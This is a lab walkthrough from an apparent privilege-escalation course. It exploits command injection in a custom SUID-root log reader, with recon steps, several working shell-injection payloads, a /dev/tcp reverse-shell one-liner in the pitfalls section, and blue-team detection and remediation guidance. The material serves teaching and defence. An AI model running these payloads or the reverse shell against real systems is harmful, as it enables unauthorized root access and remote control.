# C01 — Station D: Command Injection in a Custom SUID Tool

> **Host:** `hollow-fileproc-01`  ·  **Foothold:** `labuser1 : password123`  ·  **Binary:** `/usr/local/bin/logreader`  ·  **Difficulty:** ★★☆☆
>
> Chapter 01 index: [[Chapter-01-Overview]]  ·  Previous: [[C01-Station-C-PATH-Hijack]]  ·  Next: [[C01-Station-E-Shared-Object-Hijack]]

A custom root tool reads your input and pastes it straight into a shell command. You hand it a `;`, and the shell runs whatever you put after — as root. This station is the classroom example of **CWE-78: OS Command Injection** living inside a SUID binary.

---

## 1. Mission brief (in-world)

> Intel sweep of `hollow-fileproc-01` turned up a custom root helper called `logreader` the admins slapped together to let the on-call engineer tail log files without `sudo`. Word is it takes a filename argument and prints the log. You know what admins forget. Get the argument to carry more than a filename, and ride it to root.

If you're unsure what a SUID bit is or why it matters, read [[Chapter-01-Overview]] first — this station assumes that groundwork.

---

## 2. Recon

Every box, every time: **find what runs as somebody more powerful than you.**

```bash
find / -perm -4000 -type f 2>/dev/null
```

Flags explained:

| Flag | What it means |
|------|---------------|
| `/` | Start the search from the filesystem root — walk everything. |
| `-perm -4000` | Match files whose permission bits **include** `4000` (the SUID bit). The leading dash means "at least these bits set." |
| `-type f` | Regular files only — skip directories, symlinks, sockets. |
| `2>/dev/null` | Throw away stderr. `find` yells about unreadable dirs; you don't care. |

Expected output on this box:

```text
/usr/bin/su
/usr/bin/sudo
/usr/bin/mount
/usr/bin/umount
/usr/bin/passwd
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/local/bin/suid-find
/usr/local/bin/suid-python
/usr/local/bin/logstats
/usr/local/bin/logreader
/usr/local/bin/report
```

Everything in `/usr/bin/*` is standard distro furniture. The five oddballs under `/usr/local/bin/` are the planted vulnerabilities — Station D is `logreader`.

Zoom in on it:

```bash
ls -l /usr/local/bin/logreader
```

```text
-rwsr-xr-x 1 root root 16248 ... /usr/local/bin/logreader
```

Decode the perm bits:

| Slot | Chars | Meaning |
|------|-------|---------|
| Type | `-` | Regular file. |
| Owner perms | `rws` | Read, write, execute **and** SUID. That lowercase `s` in the execute slot is the tell — the file runs with the owner's effective UID. |
| Group perms | `r-x` | Read and execute for the file's group. |
| Other perms | `r-x` | Read and execute for everyone else. |
| Owner / Group | `root root` | Owner is root. Combined with SUID, running it gives `euid=0`. |

Now talk to the binary. Start with no arguments to learn how it wants to be called:

```bash
/usr/local/bin/logreader
```

```text
usage: /usr/local/bin/logreader <logfile>
```

It expects one positional argument. Try a harmless filename:

```bash
/usr/local/bin/logreader test
```

```text
/bin/cat: /var/log/test: No such file or directory
```

That error is pure gold. The binary is shelling out to `/bin/cat` and prepending `/var/log/` to your input — you just leaked its internal command shape without even opening a disassembler. Confirm it reads a real log:

```bash
/usr/local/bin/logreader dpkg.log
```

```text
2026-11-12 10:14:03 startup packages configure
...
```

(If `/var/log/dpkg.log` doesn't exist on your container, `syslog` or `bootstrap.log` works — any real file under `/var/log/`.)

One more confirmatory step — peek at the constant strings baked into the binary:

```bash
strings /usr/local/bin/logreader | grep -E 'cat|/var/log|usage'
```

```text
/bin/cat /var/log/%s
usage: %s <logfile>
```

That `%s` is a `printf`/`snprintf` format specifier. The binary is doing something like `snprintf(cmd, ..., "/bin/cat /var/log/%s", argv[1])` and then handing `cmd` to a shell. Three pieces of evidence — the error message, the strings, the usage line — all point to the same shape.

---

## 3. The flaw

`logreader` concatenates your argument directly into a shell command and executes it via `system()` — no quoting, no validation, no escape.

---

## 4. The exploit

The payload is one line. Deliver it with the argument quoted so **your** shell doesn't eat the `;` before it reaches `logreader`:

```bash
/usr/local/bin/logreader 'x; /bin/bash'
```

What happens inside the binary:

```text
cmd = "/bin/cat /var/log/x; /bin/bash"
system(cmd)
```

`system()` spawns `/bin/sh -c "/bin/cat /var/log/x; /bin/bash"`. The shell sees two commands joined by `;`. The first (`/bin/cat /var/log/x`) fails loudly — `x` doesn't exist. The second (`/bin/bash`) starts an interactive shell. And because `logreader` has already called `setuid(0); setgid(0);` by then, that shell inherits `uid=0`.

Prove it:

```bash
id
```

```text
uid=0(root) gid=0(root) groups=0(root),1001(labuser1)
```

Capture the flag:

```bash
cat /root/flag.txt
```

```text
R2R{su1d_b1ts_are_forever_check_your_perms}
```

Done. You are root.

### Payload variations

Any shell metacharacter that terminates or branches a command works:

```bash
/usr/local/bin/logreader 'x | /bin/bash'          # pipe
/usr/local/bin/logreader 'x && /bin/bash'          # chained on success (x fails, so skip)
/usr/local/bin/logreader 'x || /bin/bash'          # chained on failure (x fails -> shell)
/usr/local/bin/logreader '$(/bin/bash)'            # command substitution
/usr/local/bin/logreader '`/bin/bash`'             # backtick command substitution
```

The `;` version is the canonical teaching case because it's the simplest. The important thing is understanding **why** each works — they all push extra tokens into a command line that the vulnerable code trusted to be a filename.

> You might see sources that write `/bin/bash -p` here (keep privileges). That is a reflex from Station A, where `-p` is required. **Not needed here** — see Section 5.

---

## 5. Why it works (the mechanic)

Three facts stack to give you root:

1. **SUID + `setuid(0)` fully elevates the process.** The binary ships SUID-root, so its effective UID starts at `0`. The first thing `main()` does is call `setuid(0)` and `setgid(0)` — that promotes the **real** UID and GID to `0` as well. From this point on, every child the process spawns inherits a full root identity with no "drop" to worry about.
2. **`system()` means `sh -c`.** `system("…")` doesn't just run a program — it hands the string to `/bin/sh -c`. The shell then parses `;`, `|`, `&&`, `$(...)`, backticks, globs, redirections — the whole language.
3. **Unsanitized concatenation is an injection point.** The binary built the command with `snprintf(cmd, 512, "/bin/cat /var/log/%s", argv[1])`. The `%s` is a string paste, not a quote-safe interpolation. Anything you put in `argv[1]` lands verbatim inside a sentence the shell will parse.

Union: your "filename" becomes a second shell command inside a root process.

### Timeline

| Time | Who | What |
|------|-----|------|
| T+0 | You (labuser1) | `/usr/local/bin/logreader 'x; /bin/bash'` |
| T+0 | Kernel | `execve` on `logreader`. Because of the SUID bit, sets process `euid=0` (owner's UID). `ruid` still `1001`. |
| T+0.001 | `logreader` `main()` | `setuid(0)` promotes `ruid` to `0`. `setgid(0)` promotes `rgid` to `0`. Process is now **fully** root. |
| T+0.002 | `logreader` | `snprintf` builds `/bin/cat /var/log/x; /bin/bash` into `cmd`. |
| T+0.003 | `logreader` | `system(cmd)` → `fork()` + `execve("/bin/sh", "-c", cmd)`. Child inherits `uid=0, euid=0`. |
| T+0.004 | `/bin/sh` | Parses the string. Sees two commands. Runs `/bin/cat /var/log/x` — fails, no such file. |
| T+0.005 | `/bin/sh` | Runs the second command: `/bin/bash`. Still `uid=0`. Interactive prompt. |
| T+0.006 | You | `id` says `uid=0(root)`. Read the flag. |

Why `-p` isn't needed here (unlike [[C01-Station-A-GTFOBins-find]]): bash drops its effective UID back to the real UID *on startup* only if `euid != ruid`. In Station A, `find` leaves `ruid=1001, euid=0`, so bash without `-p` would drop back to UID 1001. In Station D, `setuid(0)` already made `ruid=0, euid=0` — there's nothing to drop.

---

## 6. Pitfalls

Six real-reader traps:

1. **Forgetting to quote the argument.** `logreader x; /bin/bash` executes `x` in **your** shell first, then runs `logreader` with no args. Always wrap the payload in single quotes.
2. **Using double quotes with `$(...)` without escaping.** `"x; $(id)"` expands `$(id)` in *your* shell before `logreader` ever sees it. Use `'single quotes'` for anything containing `$`, backticks, or `!`.
3. **Expecting `bash` without `-p` to always drop privs.** It drops only when `euid != ruid`. Station A needs `-p`; Station D does not — because `logreader` calls `setuid(0)` early, equalizing the UIDs. Reading the source (`strings`, `objdump`, or the C file itself when available) tells you which case you're in.
4. **Trying `LD_PRELOAD` first.** Reflex says "ship a malicious library, preload it." The loader ignores `LD_PRELOAD` and `LD_LIBRARY_PATH` for SUID binaries (secure-execution mode, `AT_SECURE=1`). That attack belongs to [[C01-Station-E-Shared-Object-Hijack]], and even there it works only because the *RPATH* is baked in, not because of environment variables.
5. **Assuming a non-interactive shell is useless.** If `logreader` is called over a pipe where no TTY is attached, `/bin/bash` may exit immediately. Upgrade by spawning a login shell, redirecting from `/dev/tty`, or pivoting to a reverse shell: `'x; /bin/bash -c "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"'`.
6. **Expecting the exploit to persist across container rebuilds.** `docker compose up -d --build --force-recreate target-suid` wipes the box. Your flag read still counts; next session you start over.

---

## 7. Blue team — detect

### Static review — find the bug in the source

Shell-string construction next to a shell-exec call is the fingerprint:

```bash
grep -rnE 'system\(|popen\(|execl?p?\(' /path/to/source 2>/dev/null
```

Flags explained:

| Flag | Meaning |
|------|---------|
| `-r` | Recurse into directories. |
| `-n` | Print line numbers. |
| `-E` | Extended regex — allows alternation `\|`. |
| `2>/dev/null` | Drop permission-denied noise. |

Then eye the context. If the call feeds a buffer that got built with `snprintf`, `strcat`, `strcpy`, or `sprintf` from user input, you have an injection. Semgrep catches this too:

```bash
semgrep --config p/command-injection /path/to/source
```

### Binary-level audit — find the bug without source

```bash
for b in $(find / -perm -4000 -type f 2>/dev/null); do
  if strings "$b" 2>/dev/null | grep -qE '^/bin/(sh|bash|cat|grep).*%[sd]'; then
    echo "SUSPICIOUS (format-string-to-shell): $b"
    strings "$b" | grep -E '^/bin/.*%[sd]' | sed 's/^/    /'
  fi
done
```

A SUID binary that both calls a shell *and* embeds a `%s` in a command template is a near-certain injection target.

### Runtime — catch the exploit as it fires

An `auditd` rule on the SUID helper, watching every `execve` it spawns:

```text
-a always,exit -F arch=b64 -S execve -F path=/usr/local/bin/logreader -k suid_logreader
```

Flags explained:

| Field | Meaning |
|-------|---------|
| `-a always,exit` | Audit on syscall exit. |
| `-F arch=b64` | 64-bit syscall table. |
| `-S execve` | Watch the `execve` syscall. |
| `-F path=…` | Restrict to execs *of* this binary. |
| `-k suid_logreader` | Tag matching records with a searchable key. |

Hunt the tag after an incident:

```bash
ausearch -k suid_logreader --start today
```

A legitimate `logreader` invocation `execve`s `/bin/cat` once. An exploited one `execve`s `/bin/sh`, then `/bin/bash`, then possibly `id`, `cat /root/flag.txt`, `nc`, etc. The anomaly stands out.

---

## 8. Blue team — fix

### The quick fix (contain, now)

Strip the SUID bit so the vulnerability no longer runs as root:

```bash
chmod u-s /usr/local/bin/logreader
ls -l /usr/local/bin/logreader
```

Expected after:

```text
-rwxr-xr-x 1 root root ... /usr/local/bin/logreader
```

If the tool isn't needed at all, delete it: `rm /usr/local/bin/logreader`. Confirm ownership is root and that no other user can replace it:

```bash
chown root:root /usr/local/bin/logreader
chmod 0755 /usr/local/bin/logreader
```

### The structural fix (do it right)

The bug isn't "the SUID bit" — it's "trusting user input into a shell." Fix the code:

- **Never build shell strings from input.** Replace `system()` with `execve()` and an argument **vector**, so each element is a distinct argv slot the shell can't re-split:
  ```c
  char *args[] = { "/bin/cat", path, NULL };
  execve("/bin/cat", args, envp);
  ```
- **Validate the input against an allow-list.** Reject anything containing `/`, `..`, `;`, `|`, `` ` ``, `$`, `&`, newline, or NUL. Reject anything over N bytes.
- **Skip the shell entirely.** Use `openat(dirfd, name, O_RDONLY | O_NOFOLLOW)` where `dirfd` is an already-opened handle to `/var/log/`, then `splice`/`sendfile`/`read`+`write` the bytes out. No shell, no `cat`, no injection surface.
- **Drop privileges the moment you don't need them.** `logreader` only needs root long enough to open the file — after that, call `setresuid(ruid, ruid, ruid)` and permanently drop before touching user input.

### Baseline so this doesn't recur

Inventory your SUID surface once, keep the inventory, and diff on every build:

```bash
find / -perm -4000 -type f 2>/dev/null | sort > /etc/suid.baseline
# in CI, after every image build:
diff /etc/suid.baseline <(find / -perm -4000 -type f 2>/dev/null | sort) || fail
```

And mount user-writable filesystems `nosuid` — `/home`, `/tmp`, `/var/tmp` — so a planted SUID binary there is inert even if an operator fat-fingers a `chmod`.

---

## 9. What you learned

- **Any shell-exec of a user-controlled string is a command-injection primitive.** The vector doesn't need a web form. `system()`, `popen()`, `execlp()`, Python's `os.system`, Node's `child_process.exec`, shell scripts with unquoted `$VAR`, cron jobs that `source` writable files — same bug class, same payload shape. This same pattern appears in [[C02-Station-A-Writable-Cron-Script]] (code that runs *because* cron runs it) and [[C02-Station-B-Writable-Sourced-Config]] (code smuggled in through a sourced config).
- **`system()` is a shell call, not a function call.** If a tool reaches `system()` with any input that originated with a user, assume shell metacharacters work until you've proved otherwise.
- **SUID + `setuid(0)` = full root.** Because the binary promotes the real UID to 0 before the shell spawns, you don't need bash's `-p`. Compare with [[C01-Station-A-GTFOBins-find]], where `find` never calls `setuid`, so you do. Knowing which case you're in comes from reading the binary, not from reflex.
- **Fix the shape of the code, not just the bit.** `chmod u-s` closes this one door; replacing `system()` with an `execve` vector closes every door of that shape in the program. See [[SUID-Privesc-Reference]] for the universal remediation table.
- **Recon speaks louder than exploits.** You decoded Station D from an error message, a `strings` dump, and a usage line — before touching the attack. That habit scales: in bigger engagements, it's how you decide which of twenty candidates is worth popping. The [[Blue-Team-Playbook]] has the detection and baselining rules every defender should ship.
